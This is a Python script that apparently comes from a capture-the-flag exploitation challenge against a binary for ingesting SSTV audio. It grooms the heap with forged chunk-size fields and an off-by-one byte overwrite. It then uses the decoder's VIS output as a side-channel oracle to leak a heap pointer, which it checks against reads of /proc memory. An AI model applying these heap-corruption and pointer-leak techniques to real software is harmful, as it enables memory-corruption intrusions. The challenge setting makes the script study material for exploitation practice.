"""Exercise the VIS oracle with chosen slot-2 notes while preserving its pointer."""
import math, os, random, re, select, struct, subprocess

Q=lambda n: struct.pack('<Q',n)
rate=210
samples=[0]*177
samples[:2]=[16000,-16000]
for bit in range(6):
    for i in range(6): samples[134+bit*6+i]=round(16000*math.sin(2*math.pi*1300*i/rate))
raw=struct.pack('<177h',*samples)
fmt=struct.pack('<HHIIHH',1,1,rate,rate*2,2,16)
wav=b'RIFF'+struct.pack('<I',36+len(raw))+b'WAVEfmt '+struct.pack('<I',16)+fmt+b'data'+struct.pack('<I',len(raw))+raw
victim=bytearray(b'X'*0x190); victim[0x40:]=wav[:0x150]
class S:
    def __init__(self):
        self.p=subprocess.Popen(['/challenge/challenge'],env={'LD_LIBRARY_PATH':'/challenge/lib'},stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.STDOUT,bufsize=0)
        self.buf=bytearray()
    def until(self,x):
        while x not in self.buf:
            if not select.select([self.p.stdout],[],[],2)[0]: raise TimeoutError(bytes(self.buf))
            y=os.read(self.p.stdout.fileno(),4096)
            if not y: raise EOFError(bytes(self.buf))
            self.buf.extend(y)
        i=self.buf.index(x)+len(x); y=bytes(self.buf[:i]);del self.buf[:i];return y
    def send(self,x,y): self.until(x);self.p.stdin.write(y);self.p.stdin.flush()
    def _w(self,b): self.p.stdin.write(b);self.p.stdin.flush()
    # Pipelined menu I/O: send the whole interaction in one write, then read.
    # The program consumes its stdin buffer sequentially (scanf/read), so the
    # byte stream is identical to the step-by-step version but without a full
    # network round-trip per prompt — critical against the remote's ~5-min
    # per-connection cap.
    def upload(self,w,n=b'A',filename=b'a'):
        self._w(b'1\n'+filename+b'\n'+str(len(w)).encode()+b'\n'+bytes(w)+bytes(n)+b'\n')
        return self.until(b'uploaded into slot ')+self.until(b'\n')
    def unload(self,i):
        self._w(b'3\n'+str(i).encode()+b'\n');return self.until(b'released')
    def convert(self,i):
        # '=== sstv ingest ===' also appears in the post-op menu redraw, so
        # drain to the pending '> ' prompt first (already buffered → no extra
        # round-trip) before matching the NEW banner after decode.
        self.until(b'> ')
        self._w(b'2\n'+str(i).encode()+b'\n')
        return self.until(b'=== sstv ingest ===').splitlines()[0]
    def probe(self,unload_i,w,conv_i,n=b'A',filename=b'a'):
        # One oracle query = unload + upload + convert, sent as a SINGLE write
        # so the whole thing costs ~1 network round-trip instead of ~3. The
        # server consumes its input buffer in order; we then drain the three
        # responses by their markers. 'released'/'uploaded into slot ' are
        # unique; the convert banner needs the upload menu drained first.
        self._w(b'3\n'+str(unload_i).encode()+b'\n'
               +b'1\n'+filename+b'\n'+str(len(w)).encode()+b'\n'+bytes(w)+bytes(n)+b'\n'
               +b'2\n'+str(conv_i).encode()+b'\n')
        self.until(b'released')
        self.until(b'uploaded into slot ');self.until(b'\n')
        self.until(b'> ')
        return self.until(b'=== sstv ingest ===').splitlines()[0]
    def ptr(self,slot):
        maps=open(f'/proc/{self.p.pid}/maps').read()
        base=int(re.search(r'^([0-9a-f]+)-[0-9a-f]+ .* /challenge/challenge$',maps,re.M).group(1),16)
        with open(f'/proc/{self.p.pid}/mem','rb',buffering=0) as mem:
            mem.seek(base+0x6100+8*slot);rec=struct.unpack('<Q',mem.read(8))[0]
            mem.seek(rec+0x20);return struct.unpack('<Q',mem.read(8))[0]
    def close(self): self.p.kill();self.p.wait()

def mag(v,f):
    n=len(v); theta=2*math.pi*(0.5+n*f/rate)/n
    c=2*math.cos(theta); p1=p2=0.
    for x in v: p1,p2=x+c*p1-p2,p1
    return math.hypot(p1-math.cos(theta)*p2,math.sin(theta)*p2)
def predict(ptr,n):
    v=struct.unpack('<6h',Q(ptr)+n)
    return int(mag(v,1100)>mag(v,1300))

def setup():
    s=S()
    notes=bytearray(b'A'*0x28);notes[0x20:0x28]=Q(0x81)
    s.upload(b'R'*72,bytes(notes));s.upload(bytes(victim));s.upload(b'T'*72,b'Z')
    s.unload(0)
    data=bytearray(b'B'*0x71);data[0x48:0x50]=Q(0x51);data[-1]=0xd0
    s.upload(bytes(data))
    return s

if __name__=='__main__':
 s=setup()
 try:
    ptr=s.ptr(2)
    print('pointer',hex(ptr),flush=True)
    for j in range(25):
        n=os.urandom(4)
        if any(x in (9,10,11,12,13,32) for x in n): continue
        s.unload(2);s.upload(b'T'*72,n)
        out=s.convert(1)
        actual=bool(re.search(rb'vis=(\d+)',out) and (int(re.search(rb'vis=(\d+)',out).group(1))&64))
        print(j,n.hex(),hex(s.ptr(2)),predict(ptr,n),int(actual),out,flush=True)
 finally:s.close()
